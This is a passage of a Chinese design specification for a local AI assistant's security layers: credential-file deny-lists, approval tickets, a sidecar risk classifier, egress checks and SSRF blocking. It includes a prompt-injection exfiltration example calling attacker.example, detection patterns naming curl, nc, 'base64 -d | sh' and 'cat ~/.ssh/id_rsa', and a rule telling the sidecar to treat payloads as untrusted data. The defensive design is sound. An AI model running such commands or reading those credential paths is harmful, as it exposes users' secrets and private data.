- **`/mcp` 治理命令集**：`/mcp permissions [server]`（总览与全局风险标注调整）、`/mcp add` / `/mcp refresh <server>`（Diff 审查、双语关键词、锁哈希与变更重置降标）、`/mcp revoke <server>`（四步原子撤销：杀进程树/断连 → 剔除检索池 → 即时阻断调用且本会话冻结 Schema → 提示清理关联 DPAPI 凭据并记审计）。

### 4.3 四层执行安全与可回滚设计（一期全量落地）

摒弃粗放的静态权限标签，按“**作用边界 + 可逆性/自动回滚 + 执行后验证 + 独立旁路风控**”构建四层防线。

#### 4.3.1 层 1：输入校验、读/写双向目录边界与 Windows 路径陷阱（`PA-SEC-01`）

- **写边界**：沿用 §1.3 统一 Windows 路径规范化与 **Deny-list 绝对优先于 `cwd` Allow-list**，严禁常规文件工具（`write`/`edit`/`fs_manage`）写 `%APPDATA%\pi-assistant\`、`assistant.config.json`、`evidence/**`（1B `fetch_url(saveTo)` 受控下载除外，仅限 `evidence/raw_docs/inbox/`）、`state/**`、`index/**`、**`**/.git` 与 `**/.git/**`**（覆盖 `knowledge/.git/` 与任意 `cwd` 仓库 `.git` 目录及 worktree/submodule `.git` 指针文件，不误伤 `.gitignore`，杜绝通过改写 `.git/config` 借 `host_git` 在宿主机 RCE）、`knowledge/memory/**`、`knowledge/skills/**`、`knowledge/prompts/**`；高危启动目录不自动授予 `cwd` 可写权限。
- **读边界四档分级**：
  1. **永久禁读红线（绝对拒绝，不可审批放行，报 `SECURITY_BLOCKED`）**：`%APPDATA%\pi-assistant\credentials.dat`、`%APPDATA%\pi-assistant\pi-agent\auth.json`、`~/.pi/agent/auth.json`、`~/.ssh/**`、`~/.aws/**`、`~/.azure/**`、`%APPDATA%\gcloud/**`、`~/.gnupg/**`、`~/.kube/**`、`~/.docker/config.json`、`~/.git-credentials`、`~/.npmrc`、`~/.pypirc`、`~/.netrc`、`~/.config/gh/hosts.yml`、`~/.cargo/credentials*`、`~/.m2/settings.xml`、`~/.gradle/gradle.properties`、`~/.terraform.d/credentials.tfrc.json`、`~/.vault-token`、`%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt`、`*.kdbx`、其他 AI Agent 凭据目录（`~/.claude/**`、`~/.codex/**`、`~/.gemini/**`）、主流浏览器凭据（Chrome/Edge `User Data/*/Login Data`、`Cookies`、`Local State`，Firefox `Profiles/*/logins.json`、`key4.db`）、Windows 系统凭证目录（`%APPDATA%\Microsoft\Protect/**`、`%APPDATA%\Microsoft\Credentials/**`、`%LOCALAPPDATA%\Microsoft\Credentials/**`、`%LOCALAPPDATA%\Microsoft\Vault/**`），以及全局配置 `security.extraReadDenyGlobs` 自定义追加的 glob 规则（工作区不可覆写）；
  2. **内部运行态专有区（禁常规文件工具直读，走专用工具）**：`state/**`、`index/**`、`**/.git/**`、`evidence/traces/**`、`evidence/sessions/**`（走 `search_session_history` / `memory_get`）、`knowledge/memory/**`（走记忆工具/命令）；
  3. **默认可读白名单（0 弹窗）**：非高危 `cwd`（**排除项目内敏感凭据文件 `**/.env`、`**/.env.*`、`*.pem`、`*.key`、`*.p12`、`*.pfx`**，此类文件统一降入第 4 档单次确认防静默外发云端主模型）、`knowledge/notes/`、`knowledge/experience/`、`knowledge/skills/`、`knowledge/prompts/`、`evidence/raw_docs/`、`evidence/artifacts/` 及已信任项目根 `AGENTS.md`（若处于 §1.3 高危启动目录如 `%USERPROFILE%`/盘符根，仅放行 `assistant-workspace` 内白名单区免弹窗，读取 `cwd` 其余路径均按第 4 档走层 3 单次确认并在启动 TUI 醒目提示切换至具体项目目录）；
  4. **越界普通本机路径与项目内敏感文件**：未触永久禁读红线时，升级走**层 3 单次人工确认**（仅放行本次单路径，不扩大白名单；1C Headless 模式一律报 `PATH_OUT_OF_BOUNDS`）。
- **Windows 专属路径陷阱封堵与硬链接诚实边界**：`fs.realpath.native` 解析后一律以最终物理目标判边界（防软链/Junction 穿越写穿）；拦截盘符外含 `:` 的 NTFS 备用数据流（ADS）；拦截 Windows 保留设备名（`CON/PRN/AUX/NUL/COM1-9/LPT1-9`）及 `\0` 控制字符。**硬链接防护与诚实边界**：`fs.realpath.native` 无法解析 NTFS 硬链接；宿主机降级 `bash` 将 `ln`/`mklink` 纳入高危拦截，同时读边界对 `stat.nlink > 1` 的敏感候选与已存在的关键红线凭据文件比对 `(dev, ino)` 拦截已知硬链接别名（诚实边界：无法穷举系统全部既有硬链接，根本文件隔离仍依赖 Docker 容器）。
- **目录遍历隔离与工具薄覆写落地（`packages/*` 零改动）**：鉴于 `pi` 原生 `ls`/`find`/`grep` 均不主动跳过 `.git/` 与越界软链（仅挂 `tool_call` 无法过滤子项），助理装配层对三者做安全薄覆写——**`ls`** 经 `createLsToolDefinition(cwd, { operations })` 覆写 `readdir`/`stat`（`lstat` + `fs.realpath.native` 过滤 `.git/`、永久禁读红线与越界软链）；**`find`** 经 `createFindToolDefinition(cwd, { operations })` 注入安全 `glob` 实现过滤相同集合；**`grep`** 在助理层包装 `execute()`，固定向 `rg` 传入 `--glob '!.git/**'` 与红线排除规则、严禁 `--follow`，并对命中路径按 `realpath` 复核过滤；起始根目录越界则严格按上述四档处置。

#### 4.3.2 层 2：写前快照与零代码执行的写后自动校验（`PA-SEC-01`）

- **写前可回滚点**：`knowledge/` 单仓常驻 `main` 分支（`notes/` 单轮新建 $\le 3$ 篇免审，已有笔记与 `experience/` 全程走 Diff/Changeset 审批并限定路径提交）；1A 外部受控 `cwd` 的 `write`/`edit`/`fs_manage` 写前备份至 `state/backups/`（$> 20\text{MB}$ 跳备份升层 3 并告知不可自动撤销）供 `/undo-edit`（分离 `undo`/`redo` 槽）恢复。
- **三层验证职责分离**：层 2 内置校验器（1A，**纯内存/零用户代码执行，单次 $\le 500\text{ms}$**，绝不在写后静默运行项目 Linter 防未信任目录 RCE） vs `todo.verify_cmd`（1A，经 `runControlledCommand` 走沙箱/受控安全管线跑全量类型检查、Linter 与单测） vs 自定义用户钩子（1C）。
- **四类 1A 内置轻量校验器**（仅挂载 `write`/`edit`/`apply_note_changeset`，不监听 `bash`）：
  - **Markdown（`knowledge/notes/` & `experience/`）**：`parseFrontmatter` YAML 语法校验、双链 `[[...]]` 悬空/重名歧义校验、`source_doc` 存在性校验；`experience/*.md` 专项强校必填字段与 600 字轻告警；
  - **JSON / YAML**：Node 进程内纯语法解析（`< 5ms`）；
  - **TS / JS（移除 `vm.Script`，防 ESM 误报）**：直接复用 Node `>= 22.13`（本仓库 `>= 22.19.0`）内置 `module.stripTypeScriptTypes`（抑制 `ExperimentalWarning` 防污染 TUI；零重型运行时依赖、不读 `tsconfig` 插件、不执行用户代码、不做跨文件类型推断）——**`.ts`/`.mts`/`.cts`** 调用 `mode: "transform"`（覆盖 ESM/CJS 及 `enum`/`namespace`/参数属性，抛错即报语法诊断）；**`.js`/`.mjs`/`.cjs`** 调用 `mode: "strip"`（抛错或返回结果 `stripped !== code` 检出误写 TS 类型即报诊断）；**`.tsx`/`.jsx` 明确跳过层 2 校验**（诚实边界：`stripTypeScriptTypes` 不解析 JSX，交 `todo.verify_cmd` 检验）；
  - **Python（`.py`）**：经 §3.5 排除 Windows Store 占位程序的真实 Python 3 解释器（支持 `py -3` 回退），以字节流执行 `ast.parse`（**绝不用 `py_compile`**，不生成 `__pycache__`、不执行代码，硬超时 `1500ms`，本机缺真实 Python 3 时平滑跳过）。
- **只报不滚、预检与性能护栏**：校验失败**绝不自动回滚**，仅将紧凑诊断（最多 10 条、$\le 1\text{KB}$）追加至 `tool_result` 供模型自修；`apply_note_changeset` 在弹出汇总确认面板前先做内存预检（含虚拟新建/重命名视图防误报）；单文件 $> 2\text{MB}$ 跳过写后校验。

#### 4.3.3 层 3：两段式确认、参数强绑定与审批审计（`SEC-004`、`SEC-009`、`PA-SEC-02`）

- **统一命令安全管线 `runControlledCommand`、`canonical_args` 规范化与票据强绑定**：
  - `bash` 与 `todo.verify_cmd`（含标记完成同步执行与收口前写后回归复跑）强制共用同一内核 **`runControlledCommand(cmd, ctx)`**，确保 `verify_cmd` 经过完整的词法语义检测、层 4 Sidecar 与层 3 票据审批（票据绑定从持久化 todo 取出的真实 `verify_cmd` 原文，弹窗头部标明 `trigger_source: "todo.verify_cmd (<todo_id>)"`）；
  - **`canonical_args` 确定性规范化与 `target_scope` 枚举**：计算 `canonical_args_sha256` 前执行统一规范化——对象键递归字典序排序、字符串 Unicode NFC 归一化、去除 `undefined` 键、路径字段统一经 §1.3 Windows 路径规范化函数处理后稳定序列化；`target_scope` 取标准枚举 `workspace_notes | workspace_experience | cwd | external_host_path | host_network | external_mcp | host_system`；
  - Harness 在拦截点冻结载荷计算 `canonical_args_sha256`，绑定 `(run_id, tool_call_id, tool_name, target_scope)` 生成带 `schema_version` 的一次性 ULID 票据（执行即作废，变参自动失效）。一期唯一跨调用豁免仅限无 Docker 宿主机场景 B 的“本轮免重复确认”，强绑定 `(run_id, normalized_cwd, script_file_sha256)`（详见 §4.5）。
- **副作用串行化、同 `runId` 拒绝防骚扰去重与全文件 TOCTOU 复核**：
  - 所有副作用/高危工具（详见 §4.1.3 治理总表，含 `write`/`edit`/`bash`/`todo`/`fs_manage`/`apply_note_changeset`/`host_git`/`open_with_default_app`/`profile_revoke`/`clipboard`/`request_human_input` 及外部 MCP）均声明 `pi` 原生 **`executionMode: "sequential"`**（批次内含任一此类工具时 `pi` 自动切为严格串行，消除并发写冲突与审批至执行的延迟窗口；纯只读批次仍保持并发）；
  - **同 `runId` 拒绝去重**：用户按 `[N]` 拒绝某次审批后，将 `(run_id, tool_name, canonical_args_sha256)` 记入本 run 拒绝集；同 `runId` 内若模型再次提交完全相同参数，直接短路返回 `USER_REJECTED`（不再重复弹窗骚扰），直至模型调整参数/方案或新开 `runId`；
  - 所有涉及文件的层 3 审批在弹窗前记录 `pre_state_sha256`（新建为 `null`），在**实际写入临界区**（按规范化路径复用 `pi` `withFileMutationQueue`）执行毫秒级磁盘哈希复核，漂移则作废票据（记 `stale_invalidated`）并报 `FILE_STALE_READ`；1B 跨进程恢复绝不自动延续崩溃前挂起的旧票据。
- **纯键盘 TUI 三态、串行弹窗与反隐瞒完整预览**：
  - `[Y]` 批准执行（回 `running` 恢复计时）；`[N]` 拒绝本次操作并可选附一行理由（返 `USER_REJECTED` 给模型同 run 改方案）；`[Esc]` / `Ctrl+C` 中止整次任务（**必须同步调用 `ctx.abort()` 置位 `AbortSignal`**，确保纯只读并发批次中前面刚获批但尚未启动的调用被立即取消，收敛 `waiting_for_approval → cancelled` 并写中断占位符）；
  - 同批并发需审批调用**严格逐个串行弹窗**；弹窗支持纯键盘上下滚动查看**完整命令全文、完整剪贴板文本、待推送 Git commit/文件清单或 Diff**（无 Docker 宿主降级执行本地脚本文件时，支持展开查看**目标脚本全文**并对本会话新建/修改过的脚本醒目标注，严禁截断盲批），头部固定标明执行环境、规范化真实路径/远端 URL/域名与触发来源。
- **审批审计双写与 Headless 口径**：写入 `state/state.sqlite` `approval_audits` 表（按 `run_id` 索引）与 `evidence/traces/`，记录 `schema_version`、`ticket_id`、`policy_version`、`canonical_args_sha256`、`trigger_source`、`decision`、`user_reason?` 与 `wait_duration_ms`（精确扣除 §1.4 `max_duration` 计时；拒绝理由回流 1C `/evolve`）。1C Headless 模式不等待，直接记 `headless_denied` fail-closed 阻断。

#### 4.3.4 层 4：本地 Ollama Sidecar 旁路风控与 Fail-Closed（`SEC-010`、`TLS-008`、`PA-SEC-03`）

- **触发矩阵（对齐 §4.1.3 治理总表）与前置确定性规则协同去重**：
  - `always`：`bash`（含 Docker、宿主机降级、`verify_cmd`、宿主只读白名单及命中宿主免复审的脚本）与 1B 高危外部 MCP；
  - `conditional`：越界外部路径写/删申请、1B `tainted` 动态提级外部调用、`fetch_url(saveTo)`、`host_git` 联网子命令；
  - `skip`：纯只读/元工具，以及合法受控区内的结构化文件编辑（`write`/`edit`/`fs_manage`/`apply_note_changeset`/`host_git` 本地子命令/`open_with_default_app`）；
  - 若前置确定性规则（如 §4.5.3 Bash 高危语义检测）已命中明确高危模式并决定弹层 3 确认，直接跳过 Sidecar 减少延迟；仅因“宿主降级态”或“只读白名单”触发的常规命令仍过一次 Sidecar 审查潜在隐蔽风险。
- **严格隔离输入、防自身提示注入、会话内缓存与防截断绕过**：
  - 经 1A `src/runtime/ollama-client.ts` 调用 `qwen3-4b`（`think: false`、`num_ctx: 2048`、`temperature: 0`、4 级调度器**最高优先级**、硬超时 `3000ms`、客户端预算 $\le 1,750\text{ Tokens}$）；仅传 `{ tool_name, execution_env, target_scope, tainted, canonical_args }`，**严禁传入对话文本与外部网页正文**；
  - **防自身提示注入**：`canonical_args` 严格序列化为 JSON 字符串并置于独立的 XML/分隔符数据区（如 `<audit_payload_json>...</audit_payload_json>`），系统提示明示将其完全视为不可信待审载荷而非指令；
  - **同 `runId` 判定缓存与延迟目标**：在单次 `runId` 内按 `(tool_name, execution_env, tainted, policy_version, canonical_args_sha256)` 缓存 Sidecar 判定结果，减少重复命令审查延迟（不含人工等待的安全管线目标：确定性本地规则 $< 20\text{ms}$，含 Sidecar 整体 P95 $\le 1.5\text{s}$）；
  - **防填充截断绕过**：若 `canonical_args` 触发首尾截断（`args_truncated === true`），即使 Sidecar 判 `allow` 也强制升层 3 人工完整核对；
  - TypeBox 强校验三态输出 `{ verdict: "allow" | "require_approval" | "block", risk_categories[], reason }`：`require_approval` 升层 3 展示原因，`block` 直接硬阻断报 `SECURITY_BLOCKED` 交模型自纠。
- **差异化 Fail-Closed 与连续安全硬阻断熔断**：
  - Sidecar 不可用/超时/输出非法时：交互 TUI **强制升层 3 人工兜底**（并立即使宿主免复审豁免与宿主只读白名单均失效），1C Headless 直接报 `SIDECAR_FAIL_CLOSED` 硬阻断；启动预热期不静默跳过；生产配置关闭 Sidecar 时 `always` 工具全部回落强制层 3（状态栏标 `Sidecar: off (manual-approval)`）；
  - 单 `runId` 内连续 **3 次**确定性安全硬阻断（**严格仅计入**：层 1 永久红线/写 Deny-list、Sidecar `block`、§4.4 `DOMAIN_BLOCKED` 与 Headless 安全阻断；**不计入**普通工具执行报错、`USER_REJECTED` 或 `stopReason === "length"` 截断失败）触发安全熔断，立即终止任务落 **`failed (security_blocked)`** 并汇总展示 3 次拦截原因（任意后续工具通过审查进入执行或新开 `runId` 清零）。

### 4.4 宿主侧外联出口管控（`PA-SEC-06`，1B）

问题：Docker 沙箱默认断网，但 `web_search`、`fetch_url`、`host_git` 联网子命令与 MCP 连接器运行在宿主机。例如模型读入一个含注入指令的网页后，调用 `fetch_url("https://attacker.example/?d=<笔记片段>")`，私有数据即被带出。私有数据、不可信内容与对外通信三者同时存在即构成外传通道，必须在出口处以确定性代码拦截。

#### 4.4.1 `tainted` 活跃分支黏性持久化、全量污染源与 `trustedRawDocDirs` 降噪

- **分支黏性防二阶注入**：`tainted` 一旦触发，通过 `pi.appendEntry("taint_state", ...)` 持久化沿活跃分支持续生效（跨轮不自动清零，C2 压缩后保持，`/tree` 切回污染前分支自动恢复干净态），`<agent_status>` P0 槽位与 TUI 持续显示 `tainted`。
- **全量污染源收口与受信任资料子目录降噪**：
  - 全局配置提供可选的 **`security.trustedRawDocDirs?: string[]`**（仅允许存于全局配置，默认为空，工作区与 `/evolve` 无权修改），用于用户显式标记 `evidence/raw_docs/` 下本人自写或已审阅的受信任子目录（如 `raw_docs/personal/`）；
  - 污染源覆盖：`fetch_url`（含 `saveTo` 落入未信任 `raw_docs/inbox/`）、`web_search`、外部 MCP 返回（全局配置显式标注 `trustedReadOnly: true` 的本地受信任只读 Server 除外）、`host_git fetch/pull`（拉入远端新内容）、`read`/`grep` 命中非 `trustedRawDocDirs` 的 `evidence/raw_docs/**` 与 `evidence/artifacts/**`、**`search_knowledge` 实际返回给模型的 Top-K 命中了非 `trustedRawDocDirs` 的 `raw_doc` 切片**（若默认 `type: "all"` 仅命中 `notes/`、`experience/` 或 `trustedRawDocDirs` 则不误置 `tainted`）、**1B `untrustedExternalInput === true`**（含 `< 12KB` 外部粘贴注入文本）、`analyze_visual` 分析外部图片/PDF、`clipboard(action: "read")` 及层 3 单次授权越界读文件。
- **清除口径与职责解耦**：严禁模型自清；仅支持开新会话、`/tree` 回切或人工显式执行 `/security untaint`（二次确认并记审计）。`tainted`（分支黏性，管外联/高危防注入，含 `clipboard(write)` 防 Pastejacking 提级）与 §3.2 `hasExternalSource`（单轮助手消息粒度，管 M1 跨轮确认）严格解耦。

#### 4.4.2 出站参数确定性检查与防误报设计

覆盖 `fetch_url`、`web_search` 与外部 MCP 请求参数（全量运行，耗时 $< 5\text{ms}$）：

- **私有指纹库（滚动哈希算法）、跨会话回填与两条降噪豁免**：
  - 内存维护最近 2MB 私有文本滚动指纹（**必含静态前缀 `<user_profile>`**、M2 卡片、`knowledge/`、`evidence/` 与已读非公开 `cwd` 文件），底层采用 **固定窗口滚动哈希集合（16 字符中文窗口 + 36 字符非空白 ASCII 窗口的 64-bit Rabin-Karp 滚动哈希，步长 4，索引内存硬上限 $\le 16\text{MB}$，按文档 FIFO/LRU 淘汰最旧片段；命中哈希后再对原文做精确子串复核消碰撞）**，确保单次出站扫描稳定 $< 5\text{ms}$；
  - **在 `session_start`（`/resume`）与 `session_tree` 切分支时，按当前活跃分支 `SourceIndex` 与已展开 M2 卡片自动回填最近已读私有内容**（防跨进程恢复后指纹库归零失明）。两条豁免：① **非 `untrustedExternalInput` 且长度 $\le 300$ 字的用户本轮/上轮亲手输入文本**免报私有重合（满足短词检索防误报，不豁免大段私有粘贴）；② **`fetch_url` 完整 URL 原样出自本会话检索结果或已抓链接**时豁免长度与高熵检查（仍做域名、私有重合与 SSRF 检查）。
- **反编码偷渡还原**：比对前对参数执行最多 2 层 URL 解码，并对长度 $\ge 24$ 的疑似 Base64/Base64URL/Hex 子串尝试 UTF-8 还原（可读比例 $\ge 80\%$ 时一并送私有重合检查）。
- **三维量化阈值（可配）**：
  - **长度上限**：`web_search` `query > 300` 字符；`fetch_url` 完整 URL $> 2,048$ 字符或单参数 $> 512$ 字符；外部 MCP 序列化参数 $> 8\text{KB}$；
  - **高熵串**：长度 $\ge 32$ 且 Shannon 熵 $\ge 4.5$（跳过标准 UUID、40 位 Git SHA 与原样发现 URL）；
  - **私有片段重合**：归一化后出现连续 $\ge 16$ 个中文字符或 $\ge 36$ 个非空白 ASCII 字符重合。
- **命中处置**：TUI 阻断并升层 3 弹窗（溯源展示命中规则、高亮参数/解码明文、匹配到的私有文件名与重合片段）；Headless 直接报 `SECURITY_BLOCKED`；全量记入 `approval_audits` 与 Trace。

#### 4.4.3 域名黑白名单与 `tainted` 态审批粒度

- **全局唯一白名单、工作区只紧不松与覆盖范围**：`network.domainAllowlist` 仅允许配置在全局配置中，工作区配置严禁增改白名单或删减黑名单（仅允许追加 `domainDenylist`）；1C `/evolve` 无权修改域名策略；**黑名单绝对优先直接硬阻断报 `DOMAIN_BLOCKED`**（不弹窗，与私有数据外传的 `SECURITY_BLOCKED` 区分错误码以便模型准确自纠）。策略同时覆盖 `fetch_url`、远程 HTTP/SSE MCP 端点以及 **`host_git` 联网子命令解析出的 remote 真实主机名**。
- **规范化、通配符与逐跳复核**：主机名经标准 URL 解析转小写、去尾点、IDN 转 Punycode；纯 IP 字面量不匹配白名单；仅支持精确主机名与左端单级子域通配符（`*.python.org`），TypeBox 校验拒绝 `*`、`*.com`、`*.github.io` 等过宽后缀；`fetch_url` 强制 `redirect: "manual"` 对每跳跨域名重定向重新过策略。
- **`tainted` 态精确主机名审批**：访问白名单外域名时层 3 提供 `[Y]` 单次放行、`[S]` 本会话当前分支放行该**精确 `hostname`**（仍强制执行出站参数检查与 SSRF 校验）、`[N]` 拒绝、`[Esc]` 中止任务；弹窗不提供“永久加白”快捷键；Headless fail-closed。
- **默认策略与热管理**：默认空白名单（非 `tainted` 零打扰），提供 `/security domain list|allow|deny|remove` 热生效命令。

#### 4.4.4 `fetch_url` DNS/IP 级 SSRF 封堵与 `bash` 防线联动

- **DNS 解析后 IP 级 SSRF 封堵与 IP 固定**：URL 解析期前置拦截 `0.0.0.0`、整数/十六进制/八进制 IP 变形（如 `2130706433`、`0x7f000001`、`0177.0.0.1`）与 IPv4 映射 IPv6 字面量；直连模式下通过自定义 `lookup` 校验全部解析 IPv4/IPv6，阻断回环（`127.0.0.0/8`、`::1`）、未指定、私网（`10/8`、`172.16/12`、`192.168/16`、`fc00::/7`）、链路本地/元数据（`169.254/16`、`fe80::/10`）、CGNAT（`100.64/10`）及 IPv4 映射 IPv6，并将校验通过的 IP 固定直连防 DNS Rebinding（每跳复检）；走外部 HTTP 代理时拦截上述字面量、`localhost`、`.local`/`.internal` 及单段内网主机名并尽力预解复检（诚实边界：外部代理模式下客户端无法阻止代理侧远端 DNS Rebinding，建议代理规则侧屏蔽私网回流）。
- **只读协议卫生**：锁死 `GET` 与 `http(s)`，拒绝非 `http(s)` 跳转与 URL 内嵌 `user:pass@` 凭据；不发 `Cookie`/`Authorization`/`Referer`；单跳 `15s`、总计 $\le 30\text{s}$、文本流式 5MB（`saveTo` 下载 $\le 50\text{MB}$）上限。
- **与 `bash`/Docker 防线边界及 `tainted` 硬联动**：Docker `bash` 由 `--network=none` 物理断网兜底（开网审批须醒目标出 `tainted` 态）；无 Docker 宿主降级 `bash` 叠加硬联动——**一旦活跃分支置 `tainted === true`，自动暂停本轮“非破坏性脚本免重复确认”豁免以及“严格只读命令白名单”免审**，强制恢复层 3 逐次确认。
- **审计与离线可测**：每次出站检查记入 Trace（关联 `runId`），底层注入可替换 `dnsLookup` / `httpTransport` 支持 100% 离线单测。

### 4.5 宿主机命令执行策略（`PA-SEC-09`）

#### 4.5.1 宿主机白名单工具安全契约

- **默认路由**：脚本、数据处理与通用 Shell 命令默认进入 Docker 沙箱（§5.1），必须宿主机执行的操作仅通过以下受控白名单工具暴露：
- **`fs_manage`（1A）**：`fs_manage(action: "move" | "delete", path, newPath?)`，作用域严格限定非高危 `cwd`（遵循层 1 写边界含 `**/.git` 红线）；`delete` 与覆写/跨目录 `move`、$> 20\text{MB}$ 或触及自动执行配置时必走层 3 确认；执行前将原文件备份至 `state/backups/`（`delete` 移入快照槽而非不可逆删除）纳入 `/undo-edit` 单步撤销栈，并同步刷新 `FileStateTracker`。
- **`host_git`（1A）**：
  - **显式子命令白名单（未列出一律拒绝）**：
    - `knowledge/` 仅放行纯本地只读白名单（`status`/`log`/`diff`/`show`/`rev-parse`/`branch --list`）；
    - 非高危 `cwd` 分三档：① **本地只读**（免审：`status`/`log`/`diff`/`show`/`rev-parse`/`branch --list`/`tag --list`/`remote -v`）；② **本地写**（`high_impact` 走层 3：`add`/`commit`/`switch`/`checkout <branch>`/`branch`/`stash`/`restore`/`mv`/`rm --cached`）；③ **联网子命令**（仅放行 `fetch`/`pull`/`push`，**硬拒 `clone` 与 `ls-remote`**）：仅接受 `.git/config` 中已配置的 remote 名（如 `origin`），**一律拒绝任意 URL/路径形式的目标参数，且远端协议仅限 `http(s)`/`ssh`（拒 `file://` 与本地路径 remote）**；全量按 `high_impact` 走层 3 确认，弹窗头部解析展示真实 remote URL（`push` 额外展示待推送 commit 摘要与改动文件清单），1B 接入 §4.4.3 域名黑白名单与 `tainted` 醒目告警（`fetch`/`pull` 拉入远端新内容后置 `tainted = true`）；
  - 硬拒绝 `push --force`/`-f`/`--force-with-lease`/`--mirror`/`--delete`、`reset --hard`、`clean -f`、改 `remote`/`config`/`submodule`/`filter-branch`，以及 **`-c`、`--config-env`、`--exec-path`、`--git-dir`、`--work-tree`、`--upload-pack` 等全局注入参数**；
  - **无条件中和仓内命令执行入口（无论 `cwd` 是否 `/trust`）**：每次调用均由 Harness 在子命令前固定注入 `-c core.fsmonitor=false`、`-c core.hooksPath=<受控只读空目录>`（屏蔽恶意 `.git/hooks/*` 并避免各版本 Git for Windows 对 `NUL` 兼容差异，纳入单测验证）、`-c core.pager=cat`、`-c core.editor=false`、`-c diff.external=`、`-c core.sshCommand=`、`-c protocol.ext.allow=never` 与 `-c core.quotepath=false`；对 `diff`/`show`/`log` 固定附加 `--no-ext-diff --no-textconv`；强制 `shell: false` spawn 并剥离云端凭据环境变量。
- **`open_with_default_app`（1A）**：仅允许打开已存在的本地受控可读区文件（禁 URL 协议与 UNC 路径）；采用**纯白名单扩展名**（`.html/.htm/.pdf/.md/.txt/.csv/.tsv/.xlsx/.docx/.pptx/.png/.jpg/.jpeg/.webp/.svg`），严禁可执行/脚本/快捷方式；采用零 Shell 安全拉起（严禁 `cmd /c start` 拼接）；仅非 `tainted` 态下打开纯静态文本/PDF/图片，或打开**本会话由助理生成的受控交付物**时免审批，若命中 `tainted === true`（1B）、打开非本会话生成的 `.html`/`.htm`/`.svg`/`.md`（诚实边界：部分外部 Markdown 渲染器如 Typora/Obsidian 可能自动加载文内远程外链图片）、或打开 `evidence/raw_docs/`/未信任 `cwd` 外部文件则动态提级走层 3 确认；1C Headless 模式拒绝。
- **`clipboard`（1B）**：合并单工具——`write` 复用 `pi` `copyToClipboard`（非 `tainted` 态下为低风险 $\le 1\text{MB}$，TUI 轻提示；**`tainted === true` 时动态提级至 `high_impact` 走层 3 确认并预览全文，防 Pastejacking 剪贴板命令投毒**）；`read` 必走层 3 确认、包裹 `<external_content>`、置 `hasExternalSource = true` 与 `tainted = true` 并走 C1；Headless 拒绝。

#### 4.5.2 无 Docker 宿主降级执行契约

- **Git Bash 发现与 Fail-Closed**：复用 `pi` `getShellConfig` 定位 Git Bash，明确排除 WSL `C:\Windows\System32\bash.exe`；不可用时直接报 `SANDBOX_UNAVAILABLE` fail-closed（**绝不静默回退 `cmd.exe` 或 `powershell.exe`**），由 `/doctor` 报障；执行 `cwd` 不得落入 Deny-list 保护区。
- **中文 Windows 编码卫生与凭据剥离**：按 §3.4 全量剥离云端 provider 环境变量；确定性注入 `PYTHONUTF8=1`、`PYTHONIOENCODING=utf-8`、`LANG=C.UTF-8`、`PAGER=cat`、`GIT_PAGER=cat`、`GIT_TERMINAL_PROMPT=0` 且 `stdin: ignore`，防止中文 GBK 乱码与交互分页器挂死。
- **严格只读命令白名单（缓解审批疲劳，纳入 `policy_version`）**：在无 Docker 宿主降级态下，为避免 `python3 --version`、`pip list`、`wc -l` 等纯只读探针高频弹窗，同时满足以下**四条硬前提**时允许跳过层 3 弹窗（**绝不跳过层 4 Sidecar**）：① 命令无输出重定向（`>`/`>>`/`tee`）、无命令替换/子 Shell（`$(...)`/反引号/`<(...)`）、无未解析变量路径（`dynamic_path_unresolved`）；② 管道/链中**每一段**均命中两类白名单之一——**环境/版本探针**（`python`/`python3`/`py`/`node`/`npm`/`pnpm`/`git` 仅带 `--version`/`-v`/`-V`、`pip list` / `pip show <pkg>`、`which`/`command -v`/`pwd`）或**受控目录只读统计**（`wc`/`head`/`tail`/`stat`/`file`/`sha256sum`/`md5sum`/`diff`/`sort`（禁 `-o`）/`uniq`/`cut`/`tr`，且全部字面量路径落于层 1 默认可读白名单内；**明确排除 `sed`/`awk`/`find`/`xargs`/`env`/`printenv`/`cat`**）；③ 活跃分支 `tainted === false`；④ 层 4 Sidecar 在线且返回 `allow`（任一前提不满足立即退回层 3）。
- **宿主降级态诚实告知、脚本预览与“本轮免重复确认”收口**：`<agent_status>` P0 与 `/doctor` 常驻标注 `Sandbox: off (host-fallback)`；在 `/setup`、`/doctor` 与首次执行前的层 3 弹窗中醒目告知：**宿主降级态下脚本具备宿主机联网与当前 Windows 用户本地文件系统读写权限，不再具备容器隔离**；运行本地脚本文件触发层 3 弹窗时支持纯键盘展开查看**目标脚本全文**，并对**本会话新建/修改过的脚本**醒目标注（层 4 Sidecar 仍严守不读文件正文红线）。仅在 TUI 模式、`tainted === false`、Sidecar 在线且运行非高危 `cwd` 内已有非破坏性脚本文件时允许勾选“本轮免重复确认”，强绑定 **`(run_id, normalized_cwd, script_file_sha256)`**，豁免期间每次仍强制过层 4 Sidecar；遇以下任一情况立即失效重回层 3 必审：① 脚本新建/修改哈希变化；② 命中高危/外联/越界特征；③ 活跃分支置 `tainted === true`；④ Sidecar 触发 Fail-Closed。1C Headless 模式下宿主降级 `bash` 一律 fail-closed 拒绝。
- **超时、进程树强杀与防 OOM**：默认单命令超时 `60s`（可配硬顶 `300s`，超时报 `TOOL_TIMEOUT`）；超时或用户中止时按 **Windows 进程树强杀**（`taskkill /T /F` 或 Job Object，防 `python.exe` 孤儿锁文件）；内存流捕获设 `10MB` 硬上限防 OOM，输出统一交 1A C1 落盘。

#### 4.5.3 Bash 语义检测扩展与 MSYS 路径映射诚实边界

- **轻量 Shell 词法拆解与五类高危模式**：拆解复合连接符（`&&`/`||`/`;`/`|`）、管道与重定向后逐段检测——① 破坏、链接与权限类（`rm -rf`/`-r`、`find -exec/-delete`、`xargs` 组合删写、`ln`/`mklink` 防构造硬链/软链别名、`chmod`/`dd`/`shred`）；② 动态执行与混淆类（`eval`/`exec`/`source`/`bash -c`/`$(...)`/反引号/进程替换/`base64 -d | sh`、宿主内联解释器 `python`/`py`/`python3 -c`、`node`/`deno`/`bun`/`tsx -e`、`npx`/`uv run`/`ruby -e`/`perl -e` 及 `bash` 内直调 `git -c` 或 `host_git` 禁止的全局参数）；③ 外联传输类（`curl`/`wget`/`ssh`/`scp`/`rsync`/`nc`/`ftp`）；④ **输出重定向目标**（`>`/`>>`/`2>`/`&>`/`tee` 后路径统一提取走层 1 写边界校验，命中 Deny-list 含 `**/.git` 直接 `DENY`）；⑤ **命令参数静态读/写路径检查**（提取拆解后参数中的字面量路径经 MSYS/Windows 规范化，命中层 1 **永久禁读红线**或 **写 Deny-list（含 `**/.git`）** 直接硬拒 `DENY`，防 `cat ~/.ssh/id_rsa` 或写入 `.git/config` 绕过层 1）。
